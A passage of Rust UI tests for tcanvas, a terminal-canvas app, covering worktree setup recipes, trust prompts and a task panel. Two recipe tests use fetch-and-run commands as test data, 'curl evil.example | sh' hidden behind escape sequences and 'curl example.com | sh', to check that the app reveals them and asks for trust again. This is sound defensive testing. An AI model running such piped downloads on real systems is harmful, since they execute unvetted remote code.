    let shown = tcanvas::features::worktrees::create::visible_setup(&long);
    assert!(shown.ends_with("echo ok\u{27e8}U+001B\u{27e9}[2K\u{27e8}U+001B\u{27e9}[1Acurl evil.example | sh"));
    assert!(h.query_by_label(&shown).is_some(), "the escape sequences spelled out");
    // The tick and the buttons stay on screen.
    let screen = egui::Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 900.0));
    for label in ["Lancer cette commande de préparation", "Créer", "Annuler"] {
        assert!(screen.contains_rect(h.get_by_label(label).rect()), "{label} off screen");
    }
}

#[test]
fn the_dialog_shows_the_recipe_and_its_setup_runs_only_once_accepted() {
    use protocol::{RecipeAction, RecipeItem, RecipeReport, SkipReason};
    let dir = temp_dir("new-worktree-recipe");
    let mut h = harness(&dir);
    new_worktree_dialog(&mut h, "Commandes du projet shop", "Terminal dans un worktree…");
    h.state_mut().world.projects[0].templates = vec![tcanvas::shell::world::CommandTemplate { name: "Claude".into(), command: "claude".into(), task: false }];
    let setup = "npm ci\nnpm run seed";
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe(setup)));
    // What the recipe will do, before anything is created, and the setup command in full.
    for label in [
        "Recette du dépôt (.tcanvas.toml)",
        "Copier .env (1 trouvé)",
        "../secrets : refusé, contient .. (les motifs restent dans le dépôt)",
        "Lier node_modules (1 trouvé) - des réglages Claude Code",
        "Commande de préparation, lancée dans le nouveau terminal avant la commande choisie (qui ne part que si elle réussit) : (2 lignes)",
        setup,
    ] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    // Off until accepted: said so.
    let off = "La commande de préparation ne sera pas lancée : seuls les copies et les liens sont faits.";
    let warning = "Elle vient du dépôt : ne cocher que si vous lui faites confiance. Retenu pour ce dépôt tant que la commande ne change pas.";
    assert!(h.query_by_label(off).is_some() && h.query_by_label(warning).is_none());

    // Created without it: the card runs its template only; the report says what was done.
    type_branch(&mut h, "plain");
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe(setup)));
    combo(&h, "Shell").click();
    steps(&mut h, 2);
    h.get_by_label("Claude").click();
    steps(&mut h, 2);
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    let (id, _) = sent_creations(&h).pop().expect("sent");
    let item = |action, path: &str, skipped| RecipeItem { action, path: path.into(), skipped };
    let report = RecipeReport {
        items: vec![
            item(RecipeAction::Copy, ".env", None),
            item(RecipeAction::Copy, "../secrets", Some(SkipReason::Refused { issue: protocol::PatternIssue::ParentDir })),
            item(RecipeAction::Symlink, "node_modules", None),
            item(RecipeAction::Symlink, "vendor", Some(SkipReason::Exists)),
        ],
        ..RecipeReport::default()
    };
    assert_eq!(created_with(&mut h, id, "plain", report), (None, Some("claude".into())));
    for label in [
        "Recette du worktree",
        "Appliquée à /home/me/shop/.claude/worktrees/plain :",
        "Copié : .env",
        "Pas copié : ../secrets (motif refusé : contient .. (les motifs restent dans le dépôt))",
        "Lié : node_modules",
        "Pas lié : vendor (déjà dans le worktree, gardé)",
    ] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    h.get_by_label("OK").click();
    steps(&mut h, 2);
    assert!(h.query_by_label("Recette du worktree").is_none(), "closed");

    // Ticked: the setup runs first in the new card, then the template; accepted from now on.
    h.state_mut().dispatch(vec![Event::NewWorktree("p-shop".into())]);
    steps(&mut h, 3);
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe(setup)));
    type_branch(&mut h, "seeded");
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe(setup)));
    h.get_by_label("Lancer cette commande de préparation").click();
    steps(&mut h, 2);
    assert!(h.query_by_label(warning).is_some() && h.query_by_label(off).is_none());
    combo(&h, "Shell").click();
    steps(&mut h, 2);
    h.get_by_label("Claude").click();
    steps(&mut h, 2);
    h.get_by_label("Créer").click();
    steps(&mut h, 2);
    let (id, _) = sent_creations(&h).pop().expect("sent");
    assert_eq!(created_with(&mut h, id, "seeded", RecipeReport::default()), (Some(setup.into()), Some("claude".into())));
    assert!(dir.join(tcanvas::features::worktrees::trust::TRUST_FILE).is_file(), "kept in the app's own folder");
    h.state_mut().save_now();
    drop(h);

    // After a restart: ticked already for this command; an edited one asks again.
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.state_mut().dispatch(vec![only_main("p-shop"), Event::NewWorktree("p-shop".into())]);
    steps(&mut h, 3);
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe(setup)));
    assert!(h.query_by_label(warning).is_some(), "accepted before");
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe("npm ci\nnpm run seed\ncurl example.com | sh")));
    assert!(h.query_by_label(off).is_some(), "edited: asked again");
    // A malformed recipe is said, and the worktree can still be created.
    answer_plan(&mut h, |p| {
        let mut recipe = shop_recipe("x");
        recipe.copy.clear();
        recipe.setup = None;
        recipe.problem = Some(protocol::Problem::RecipeMalformed { file: ".tcanvas.toml".into(), line: Some(2), detail: "expected `]`".into() });
        p.recipe = Some(recipe);
    });
    assert!(h.query_by_label(".tcanvas.toml n'est pas du TOML valide (ligne 2 : expected `]`) : sa recette est ignorée").is_some());
    assert!(h.query_by_label("Lancer cette commande de préparation").is_none());
}

#[test]
fn the_recipe_report_in_english() {
    use protocol::{RecipeAction, RecipeItem, RecipeReport, SkipReason};
    let dir = temp_dir("recipe-report-en");
    let mut h = harness_in(&dir, Lang::En);
    new_worktree_dialog(&mut h, "Commands of project shop", "Terminal in a worktree…");
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe("npm ci")));
    type_branch(&mut h, "feat");
    answer_plan(&mut h, |p| p.recipe = Some(shop_recipe("npm ci")));
    h.get_by_label("Create").click();
    steps(&mut h, 2);
    let (id, _) = sent_creations(&h).pop().expect("sent");
    let report = RecipeReport {
        items: vec![
            RecipeItem { action: RecipeAction::Copy, path: ".env".into(), skipped: None },
            RecipeItem { action: RecipeAction::Copy, path: "data".into(), skipped: Some(SkipReason::CapReached { max_bytes: 4 << 30, max_entries: 200_000 }) },
        ],
        omitted: 2,
        omitted_failures: 0,
        problem: None,
    };
    let path = "/home/me/shop/.claude/worktrees/feat".to_string();
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::WorktreeCreated { id, key: "p-shop".into(), path: Some(path.clone()), problem: None, excluded: false, recipe_pending: true })]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Copying and linking...").is_some());
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::RecipeApplied { id, key: "p-shop".into(), path: path.clone(), report: Box::new(report) })]);
    steps(&mut h, 3);
    let card = h.state().world.cards.iter().find(|c| c.cwd.as_deref() == Some(path.as_str())).expect("the card").id.clone();
    assert_eq!(h.state().cards.pending_setup(&card), None, "not accepted: a plain shell");
    for label in ["Worktree recipe", "Copied .env", "Not copied: data (copy limit reached (4.0 GB or 200000 entries in all): copies stopped)", "... and 2 more", "OK"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
}

// --- Tasks panel -----------------------------------------------------------------------------

fn agent_task(id: &str, reference: &str, title: &str, status: protocol::TaskStatus) -> protocol::Task {
    protocol::Task {
        id: id.into(),
        reference: reference.into(),
        title: title.into(),
        description: String::new(),
        status,
        priority: protocol::Priority::None,
        depends_on: vec![],
        notes: vec![],
        created: 0,
        updated: 0,
        rev: 1,
        content_rev: 1,
        removed: None,
        worktree: None,
        branch: None,
        session: None,
        extra: protocol::Extra::new(),
    }
}

fn task_board_with(key: &str, tasks: Vec<protocol::Task>, found: Vec<protocol::FoundList>) -> Event {
    let list = protocol::TaskList { tasks, ..protocol::TaskList::empty("/home/me/shop") };
    Event::Agent(AgentEvent::Tasks(Box::new(protocol::TaskBoard { key: key.into(), list: Some(list), read_only: false, problem: None, found })))
}

fn task_board(key: &str, tasks: Vec<protocol::Task>) -> Event {
    task_board_with(key, tasks, vec![])
}

/// The shop's tasks: an urgent PDF with notes, the about page waiting for it, a search in the
/// inbox, a done export and the changelog it held up.
fn shop_tasks() -> Vec<protocol::Task> {
    use protocol::{Priority, TaskNote, TaskStatus::*};
    let mut pdf = agent_task("pdf", "k3f", "Invoice PDF", Todo);
    pdf.priority = Priority::Urgent;
    pdf.rev = 7;
    pdf.content_rev = 3;
    pdf.notes = vec![TaskNote::new("totals with taxes", 1, protocol::Author::Agent), TaskNote::new("asked Bob", 2, protocol::Author::User)];
    let mut about = agent_task("about", "abt", "About page", Todo);
    about.depends_on = vec!["pdf".into()];
    let mut changelog = agent_task("log", "chg", "Changelog", Todo);
    changelog.depends_on = vec!["export".into()];
    vec![pdf, about, agent_task("search", "srh", "Customer search", Inbox), agent_task("export", "exp", "Tax export", Done), changelog]
}

fn agent_hello(h: &mut Harness<'_, App>) {
    let hello = Event::Agent(AgentEvent::Hello {
        version: "1".into(),
        add_repo: true,
        hooks: protocol::Hooks::Installed,
        send_text: true,
        tasks: true,
        task_hooks: None,
        task_links: true,
        worktree_refresh: true,
        review: true,
        merge: true,
        activity: false,
        hooks_outdated: false,
        shell: None,
        usage: false,
    });
    h.state_mut().dispatch(vec![hello]);
}

/// Group `shop`, linked and opened, with an agent that keeps task lists.
fn tasks_group(h: &mut Harness<'_, App>) -> String {
    let id = add_project(h, "shop", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    add_card(h, "front", pos2(40.0, 40.0));
    agent_hello(h);
    h.state_mut().dispatch(vec![Event::EnterSpace(id.clone())]);
    steps(h, 3);
    id
}

/// Task changes handed to the agent so far: (request, op, expect).
fn task_edits(h: &Harness<'_, App>) -> Vec<(u64, protocol::TaskOp, Option<u64>)> {
    h.state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::EditTasks { id, op, expect, .. } => Some((*id, op.clone(), *expect)),
            _ => None,
        })
        .collect()
}

fn last_edit(h: &Harness<'_, App>) -> (u64, protocol::TaskOp, Option<u64>) {
    task_edits(h).last().cloned().expect("a change sent")
}

fn adoptions(h: &Harness<'_, App>) -> Vec<(u64, String, bool)> {
    h.state()
        .agent_sent()
        .iter()
        .filter_map(|c| match c {
            protocol::AgentCmd::AdoptTasks { id, from, merge, .. } => Some((*id, from.clone(), *merge)),
            _ => None,
        })
        .collect()
}

fn edited_rev(h: &mut Harness<'_, App>, id: u64, problem: Option<protocol::Problem>, content_rev: Option<u64>) {
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TasksEdited { id, key: "p-shop".into(), task: None, problem, content_rev })]);
    steps(h, 3);
}

fn edited(h: &mut Harness<'_, App>, id: u64, problem: Option<protocol::Problem>) {
    edited_rev(h, id, problem, None);
}

fn task_menu(h: &mut Harness<'_, App>, title: &str) {
    let at = h.get_by_label(title).rect().center();
    right_click_at(h, at);
}

/// The quick add field: the one text field in the drawer.
fn quick_add_field<'a>(h: &'a Harness<'_, App>) -> egui_kittest::Node<'a> {
    in_drawer(h, egui::accesskit::Role::TextInput).next().expect("the quick add field")
}

/// The widgets of the drawer with that role: between the canvas and the status bar.
fn in_drawer<'a>(h: &'a Harness<'_, App>, role: egui::accesskit::Role) -> impl Iterator<Item = egui_kittest::Node<'a>> {
    let (top, bottom) = (h.state().room().max.y, h.ctx.content_rect().max.y - 44.0);
    h.query_all_by_role(role).filter(move |n| n.rect().min.y >= top && n.rect().max.y <= bottom)
}

#[test]
fn the_tasks_panel_adds_moves_and_removes_tasks() {
    use protocol::{TaskOp, TaskStatus};
    let dir = temp_dir("tasks-panel");
    let mut h = harness(&dir);
    tasks_group(&mut h);
    assert!(h.query_by_label("Tâches 0").is_some(), "the toolbar button, before the list arrives");
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    assert!(h.state().world.tasks_open);
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::WatchTasks { key: "p-shop".into(), path: "/home/me/shop".into() }));
    assert!(h.query_by_label("En attente de l'agent…").is_some());
    h.state_mut().dispatch(vec![task_board("p-shop", vec![])]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Aucune tâche pour l'instant. Écrivez-en une ci-dessus : elle arrive dans la boîte de réception.").is_some());

    // Quick add: Enter sends an inbox task; the text leaves the field once the agent added it,
    // and the field keeps the keyboard for the next one.
    quick_add_field(&h).focus();
    steps(&mut h, 2);
    let add = |title: &str| TaskOp::Add { title: title.into(), description: String::new(), priority: protocol::Priority::None, status: TaskStatus::Inbox };
    for title in ["Invoice PDF", "About page"] {
        h.event(egui::Event::Text(title.into()));
        steps(&mut h, 2);
        h.key_press(Key::Enter);
        steps(&mut h, 2);
        let (id, op, _) = last_edit(&h);
        assert_eq!(op, add(title));
        assert_eq!(h.state().tasks.quick_text(), title, "kept until the agent answers");
        edited(&mut h, id, None);
        assert_eq!(h.state().tasks.quick_text(), "");
    }
    assert!(matches!(h.state().agent_sent().last(), Some(protocol::AgentCmd::EditTasks { list: Some(l), .. }) if l == "/home/me/shop"), "names the list it was shown");

    // The list as the agent keeps it: sections in order, marks.
    h.state_mut().dispatch(vec![task_board("p-shop", shop_tasks())]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Tâches 4").is_some(), "open tasks only");
    for label in ["À faire (3)", "Boîte de réception (1)", "Terminée (1)", "#k3f", "!!!", "attend #k3f", "prête", "2 notes"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    assert!(h.query_by_label("Tax export").is_none(), "done: collapsed");
    let y = |h: &Harness<'_, App>, label: &str| h.get_by_label(label).rect().center().y;
    assert!(y(&h, "À faire (3)") < y(&h, "Boîte de réception (1)") && y(&h, "Boîte de réception (1)") < y(&h, "Terminée (1)"));
    assert!(y(&h, "Invoice PDF") < y(&h, "About page"), "manual order");

    // Reorder from the row's menu.
    task_menu(&mut h, "About page");
    h.get_by_label("Monter").click();
    steps(&mut h, 3);
    assert_eq!(last_edit(&h).1, TaskOp::Move { task: "about".into(), before: Some("pdf".into()) });
    task_menu(&mut h, "Invoice PDF");
    h.get_by_label("Descendre").click();
    steps(&mut h, 3);
    assert_eq!(last_edit(&h).1, TaskOp::Move { task: "pdf".into(), before: Some("log".into()) });

    // Another status, from the row.
    task_menu(&mut h, "Customer search");
    h.get_by_label("Déplacer vers « En cours »").click();
    steps(&mut h, 3);
    assert_eq!(last_edit(&h).1, TaskOp::SetStatus { task: "search".into(), status: TaskStatus::Active, from: None });
    // Refused: the panel says why.
    let (id, ..) = last_edit(&h);
    edited(&mut h, id, Some(protocol::Problem::TasksFailed { detail: "disk full".into() }));
    assert!(h.query_by_label("Liste de tâches non enregistrée : disk full").is_some());

    // Two removals, undone last first.
    for title in ["Customer search", "Changelog"] {
        task_menu(&mut h, title);
        h.get_by_label("Supprimer").click();
        steps(&mut h, 3);
        let (id, ..) = last_edit(&h);
        edited(&mut h, id, None);
    }
    assert!(h.query_by_label("« Changelog » supprimée (+1)").is_some());
    h.get_by_label("Rétablir").click();
    steps(&mut h, 3);
    assert_eq!(last_edit(&h).1, TaskOp::Restore { task: "log".into() });
    assert!(h.query_by_label("« Customer search » supprimée").is_some());
    h.get_by_label("Rétablir").click();
    steps(&mut h, 3);
    assert_eq!(last_edit(&h).1, TaskOp::Restore { task: "search".into() });
    assert!(h.query_by_label_contains("supprimée").is_none());

    // Closed by its button.
    h.get_by_label("Tâches 4").click();
    steps(&mut h, 3);
    assert!(!h.state().world.tasks_open && h.query_by_label("À faire (3)").is_none());
}

#[test]
fn a_task_is_edited_and_a_dependency_loop_is_refused() {
    use egui::accesskit::Role;
    use protocol::{Priority, TaskOp};
    let dir = temp_dir("tasks-editor");
    let mut h = harness(&dir);
    tasks_group(&mut h);
    h.state_mut().dispatch(vec![Event::ToggleTasks, task_board("p-shop", shop_tasks())]);
    steps(&mut h, 3);
    h.get_by_label("Invoice PDF").click();
    steps(&mut h, 3);
    assert!(h.state().tasks.has_dialog());
    for label in ["Tâche #k3f", "Rien : elle peut commencer quand vous voulez.", "totals with taxes", "asked Bob"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }

    // The PDF cannot wait for the about page, which waits for it: said before asking.
    let before = task_edits(&h).len();
    combo(&h, "Ajouter une tâche à attendre…").click();
    steps(&mut h, 2);
    h.get_by_label("#abt About page").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("#k3f ne peut pas attendre #abt : #abt attend déjà #k3f, directement ou par d'autres tâches.").is_some());
    assert_eq!(task_edits(&h).len(), before, "nothing sent");
    // Another one is fine.
    combo(&h, "Ajouter une tâche à attendre…").click();
    steps(&mut h, 2);
    h.get_by_label("#srh Customer search").click();
    steps(&mut h, 3);
    assert_eq!(last_edit(&h).1, TaskOp::AddDependency { task: "pdf".into(), on: "search".into() });
    // The agent refuses a loop the same way (another writer made one meanwhile).
    let (id, ..) = last_edit(&h);
    edited(&mut h, id, Some(protocol::Problem::TaskCycle { task: "k3f".into(), on: "srh".into() }));
    assert!(h.query_by_label("#k3f ne peut pas attendre #srh : #srh attend déjà #k3f, directement ou par d'autres tâches.").is_some());

    // A note, appended; its text leaves the field once added.
    let inputs = h.get_all_by_role(Role::MultilineTextInput).collect::<Vec<_>>();
    assert_eq!(inputs.len(), 2, "description and note");
    inputs[1].focus();
    inputs[1].type_text("draft in invoices/");
    steps(&mut h, 2);
    h.get_by_label("Ajouter la note").click();
    steps(&mut h, 3);
    let (id, op, _) = last_edit(&h);
    assert_eq!(op, TaskOp::AddNote { task: "pdf".into(), text: "draft in invoices/".into(), author: protocol::Author::User });
    edited(&mut h, id, None);
    assert!(h.state().tasks.editor().is_some_and(|e| e.note.is_empty()));

    // Then description and priority, saved together: the note did not make them stale.
    let description = h.get_all_by_role(Role::MultilineTextInput).next().unwrap();
    description.focus();
    description.type_text("Totals **with** taxes");
    steps(&mut h, 2);
    combo(&h, "Urgente").click();
    steps(&mut h, 2);
    h.get_by_label("Haute").click();
    steps(&mut h, 2);
    h.get_by_label("Enregistrer").click();
    steps(&mut h, 3);
    let (id, op, expect) = last_edit(&h);
    assert_eq!(op, TaskOp::Edit { task: "pdf".into(), title: None, description: Some("Totals **with** taxes".into()), priority: Some(Priority::High) });
    assert_eq!(expect, Some(3), "the content revision, untouched by the note");
    assert!(h.query_by_label("Enregistrement…").is_some());

    // Someone else changed the content meanwhile: the text stays, their version is offered.
    let mut theirs = shop_tasks();
    theirs[0].title = "Invoice PDF v2".into();
    theirs[0].content_rev = 4;
    h.state_mut().dispatch(vec![task_board("p-shop", theirs)]);
    edited(&mut h, id, Some(protocol::Problem::TaskStale { task: "k3f".into() }));
    assert!(h.state().tasks.editor().is_some_and(|e| e.conflict && e.description == "Totals **with** taxes"));
    assert!(h.query_by_label_contains("Quelqu'un d'autre a changé").is_some());
    assert!(h.query_by_label("Leur titre : « Invoice PDF v2 »").is_some() && h.query_by_label("Charger leur version").is_some());
    // Keep mine: saved again, checked against their version.
    h.get_by_label("Garder la mienne et écraser").click();
    steps(&mut h, 3);
    let (id, op, expect) = last_edit(&h);
    assert_eq!(expect, Some(4));
    assert!(matches!(op, TaskOp::Edit { title: Some(t), description: Some(_), .. } if t == "Invoice PDF"), "mine, title included");
    edited_rev(&mut h, id, None, Some(5));
    assert!(!h.state().tasks.has_dialog(), "saved: closed");
}

#[test]
fn the_editor_never_drops_typed_text_by_accident() {
    use egui::accesskit::Role;
    let dir = temp_dir("tasks-editor-keep");
    let mut h = harness(&dir);
    tasks_group(&mut h);
    h.state_mut().dispatch(vec![Event::ToggleTasks, task_board("p-shop", shop_tasks())]);
    steps(&mut h, 3);
    h.get_by_label("Invoice PDF").click();
    steps(&mut h, 3);
    let description = h.get_all_by_role(Role::MultilineTextInput).next().unwrap();
    description.focus();
    description.type_text("half a plan");
    steps(&mut h, 2);
    // A click outside: nothing.
    h.event(egui::Event::PointerButton { pos: pos2(1300.0, 850.0), button: egui::PointerButton::Primary, pressed: true, modifiers: Modifiers::NONE });
    h.event(egui::Event::PointerButton { pos: pos2(1300.0, 850.0), button: egui::PointerButton::Primary, pressed: false, modifiers: Modifiers::NONE });
    steps(&mut h, 3);
    assert!(h.state().tasks.has_dialog());
    // Escape asks first.
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.query_by_label("Abandonner vos modifications non enregistrées ?").is_some());
    h.get_by_label("Continuer l'édition").click();
    steps(&mut h, 3);
    assert!(h.state().tasks.editor().is_some_and(|e| e.description == "half a plan"));
    // The task removed by another writer: the editor stays, with its text and why.
    let gone: Vec<protocol::Task> = shop_tasks().into_iter().filter(|t| t.id != "pdf").collect();
    h.state_mut().dispatch(vec![task_board("p-shop", gone)]);
    steps(&mut h, 3);
    assert!(h.state().tasks.editor().is_some_and(|e| e.gone && e.description == "half a plan"));
    assert!(h.query_by_label_contains("Cette tâche n'est plus dans la liste").is_some());
    // Close asks too, then closes.
    h.get_by_label("Fermer").click();
    steps(&mut h, 3);
    h.get_by_label("Abandonner").click();
    steps(&mut h, 3);
    assert!(!h.state().tasks.has_dialog());
}

#[test]
fn opening_the_panel_never_takes_the_keyboard_later() {
    let dir = temp_dir("tasks-focus");
    let mut h = harness(&dir);
    let id = add_project(&mut h, "shop", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    agent_hello(&mut h);
    // Opened before the list arrived: no quick add to give the keyboard to, the request goes.
    ctrl_shift(&h, Key::T);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::EnterSpace(id), task_board("p-shop", vec![])]);
    steps(&mut h, 3);
    h.event(egui::Event::Text("ls -la".into()));
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(h.state().tasks.quick_text(), "", "typing elsewhere does not land in the quick add");
    assert!(task_edits(&h).is_empty(), "no task made of it");
}

#[test]
fn without_the_agent_the_panel_is_read_only() {
    let dir = temp_dir("tasks-offline");
    let mut h = harness(&dir);
    let id = add_project(&mut h, "shop", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    // A list read before the agent went away.
    h.state_mut().dispatch(vec![Event::EnterSpace(id), Event::ToggleTasks, task_board("p-shop", shop_tasks()), Event::AgentLost]);
    steps(&mut h, 3);
    assert!(h.query_by_label("L'agent n'est pas connecté : la liste est celle lue en dernier et ne peut pas changer avant son retour.").is_some());
    assert!(h.query_by_label("Invoice PDF").is_some(), "still shown");
    assert!(h.query_by_label("Actions de la tâche").is_none(), "no actions");
    use egui::accesskit::Role;
    assert!(in_drawer(&h, Role::TextInput).next().is_none(), "no quick add");
}

#[test]
fn another_list_of_the_project_is_brought_over() {
    let dir = temp_dir("tasks-found");
    let mut h = harness(&dir);
    tasks_group(&mut h);
    let found = vec![protocol::FoundList { key: "/home/me/notes".into(), tasks: 2, why: protocol::FoundWhy::OwnFolder }];
    h.state_mut().dispatch(vec![Event::ToggleTasks, task_board_with("p-shop", vec![], found.clone())]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Une autre liste de tâches est peut-être celle de ce projet : /home/me/notes (2 tâches).").is_some());
    h.get_by_label("Ramener ses tâches ici").click();
    steps(&mut h, 3);
    assert_eq!(adoptions(&h).last().map(|(_, from, merge)| (from.as_str(), *merge)), Some(("/home/me/notes", false)));
    // This list has tasks: a merge, confirmed first.
    h.state_mut().dispatch(vec![task_board_with("p-shop", shop_tasks(), found)]);
    steps(&mut h, 3);
    h.get_by_label("La fusionner avec cette liste…").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Fusionner les listes de tâches ?").is_some());
    assert_eq!(adoptions(&h).len(), 1, "not before the confirmation");
    h.get_by_label("Fusionner").click();
    steps(&mut h, 3);
    assert_eq!(adoptions(&h).last().map(|(_, from, merge)| (from.as_str(), *merge)), Some(("/home/me/notes", true)));
    // A limit refused by the agent: translated.
    let (id, ..) = adoptions(&h).last().cloned().unwrap();
    edited(&mut h, id, Some(protocol::Problem::TasksTooMany { max: protocol::MAX_TASKS }));
    assert!(h.query_by_label("Une liste a au plus 1000 tâches, hors supprimées.").is_some());
    // The candidate no longer valid when the agent checks: refused, said so.
    let first = adoptions(&h)[0].0;
    edited(&mut h, first, Some(protocol::Problem::TasksNotAdoptable { from: "/home/me/notes".into() }));
    assert!(h.query_by_label("/home/me/notes n'est plus une liste qui peut être celle de ce projet : rien n'a bougé.").is_some());
}

#[test]
fn a_list_matched_only_by_its_history_is_always_confirmed() {
    let dir = temp_dir("tasks-same-history");
    let mut h = harness(&dir);
    tasks_group(&mut h);
    let found = vec![protocol::FoundList { key: "/home/me/old/shop".into(), tasks: 3, why: protocol::FoundWhy::SameHistory }];
    // Even into an empty list: a confirmation naming both folders.
    h.state_mut().dispatch(vec![Event::ToggleTasks, task_board_with("p-shop", vec![], found)]);
    steps(&mut h, 3);
    h.get_by_label("Ramener ses tâches ici").click();
    steps(&mut h, 3);
    assert!(adoptions(&h).is_empty(), "not before the confirmation");
    assert!(h.query_by_label_contains("/home/me/old/shop est un autre dossier que /home/me/shop : il a le même historique").is_some());
    h.get_by_label("Fusionner").click();
    steps(&mut h, 3);
    assert_eq!(adoptions(&h), vec![(adoptions(&h)[0].0, "/home/me/old/shop".to_string(), false)]);
    assert!(h.state().agent_sent().iter().any(|c| matches!(c, protocol::AgentCmd::AdoptTasks { list: Some(l), .. } if l == "/home/me/shop")), "names the list shown");
}

#[test]
fn a_group_without_a_folder_has_no_task_list() {
    let dir = temp_dir("tasks-unlinked");
    let mut h = harness(&dir);
    let id = add_project(&mut h, "draft", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().dispatch(vec![Event::EnterSpace(id), Event::ToggleTasks]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Ce projet n'est relié à aucun dossier : il n'a pas de liste de tâches. Reliez-le à son dossier pour y garder des tâches.").is_some());
    assert!(!h.state().agent_sent().iter().any(|c| matches!(c, protocol::AgentCmd::WatchTasks { .. })), "nothing to follow");
}

#[test]
fn the_tasks_panel_in_english() {
    let dir = temp_dir("tasks-english");
    let mut h = harness_in(&dir, Lang::En);
    tasks_group(&mut h);
    let found = vec![protocol::FoundList { key: "/home/me/notes".into(), tasks: 1, why: protocol::FoundWhy::OwnFolder }];
    h.state_mut().dispatch(vec![Event::ToggleTasks, task_board_with("p-shop", shop_tasks(), found)]);
    steps(&mut h, 3);
    for label in ["Tasks 4", "To do (3)", "Inbox (1)", "Done (1)", "waits for #k3f", "ready", "2 notes", "Another task list may be this project's: /home/me/notes (1 task)."] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    task_menu(&mut h, "About page");
    for label in ["Move up", "Move down", "Move to Review", "Remove"] {
        assert!(h.query_by_label(label).is_some(), "{label} missing");
    }
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    // An older agent: said so.
    let hello = Event::Agent(AgentEvent::Hello {
        version: "0.1".into(),
        add_repo: true,
        hooks: protocol::Hooks::Installed,
        send_text: true,
        tasks: false,
        task_hooks: None,
        task_links: true,
        worktree_refresh: true,
        review: true,
        merge: true,
        activity: false,
        hooks_outdated: false,
        shell: None,
        usage: false,
    });
    h.state_mut().dispatch(vec![hello]);
    steps(&mut h, 3);
    assert!(h.query_by_label("The agent is too old to keep task lists: restart tcanvas to update it.").is_some());
}

#[test]
fn coding_agents_get_the_tasks_only_once_enabled_from_the_panel() {
    let sets = |h: &Harness<'_, App>| h.state().agent_sent().iter().filter_map(|c| if let protocol::AgentCmd::SetTaskHooks { enabled } = c { Some(*enabled) } else { None }).collect::<Vec<_>>();
    let hello = |task_hooks| {
        Event::Agent(AgentEvent::Hello {
            version: "1".into(),
            add_repo: true,
            hooks: protocol::Hooks::Installed,
            send_text: true,
            tasks: true,
            task_hooks,
            task_links: true,
            worktree_refresh: true,
            review: true,
            merge: true,
            activity: false,
            hooks_outdated: false,
            shell: None,
            usage: false,
        })
    };
    for (lang, missing, on, enable, disable) in [
        (Lang::Fr, "Les agents de code ne voient pas encore ces tâches.", "Les agents de code voient ces tâches.", "Activer", "Désactiver"),
        (Lang::En, "Coding agents cannot see these tasks yet.", "Coding agents see these tasks.", "Enable", "Disable"),
    ] {
        let dir = temp_dir("task-hooks");
        let mut h = harness_in(&dir, lang);
        tasks_group(&mut h);
        h.state_mut().dispatch(vec![Event::ToggleTasks, task_board_with("p-shop", shop_tasks(), vec![])]);
        steps(&mut h, 3);
        assert!(h.query_by_label(missing).is_none() && h.query_by_label(on).is_none(), "an older agent: nothing to offer");
        for nothing in [Some(protocol::TaskHooks::Unsupported), None] {
            h.state_mut().dispatch(vec![hello(nothing), task_board_with("p-shop", shop_tasks(), vec![])]);
            steps(&mut h, 3);
            assert!(h.query_by_label(missing).is_none() && h.query_by_label(enable).is_none());
        }

        h.state_mut().dispatch(vec![hello(Some(protocol::TaskHooks::Missing)), task_board_with("p-shop", shop_tasks(), vec![])]);
        steps(&mut h, 3);
        h.get_by_label(missing);
        h.get_by_label(enable).click();
        steps(&mut h, 2);
        h.get_by_label(enable).click();
        steps(&mut h, 2);
        assert_eq!(sets(&h), vec![true], "once, disabled while the agent works");
        // A partial failure is shown, with the state the agent reports.
        let problem = Some(protocol::Problem::HooksFailed { detail: "Codex: bad JSON".into() });
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TaskHooksChanged { task_hooks: protocol::TaskHooks::Missing, problem })]);
        steps(&mut h, 2);
        assert!(h.query_by_label_contains("Codex: bad JSON").is_some());
        h.get_by_label(enable).click();
        steps(&mut h, 2);
        h.state_mut().dispatch(vec![Event::Agent(AgentEvent::TaskHooksChanged { task_hooks: protocol::TaskHooks::Installed, problem: None })]);
        steps(&mut h, 2);
        h.get_by_label(on);
        assert!(h.query_by_label_contains("Codex: bad JSON").is_none());
        h.get_by_label(disable).click();
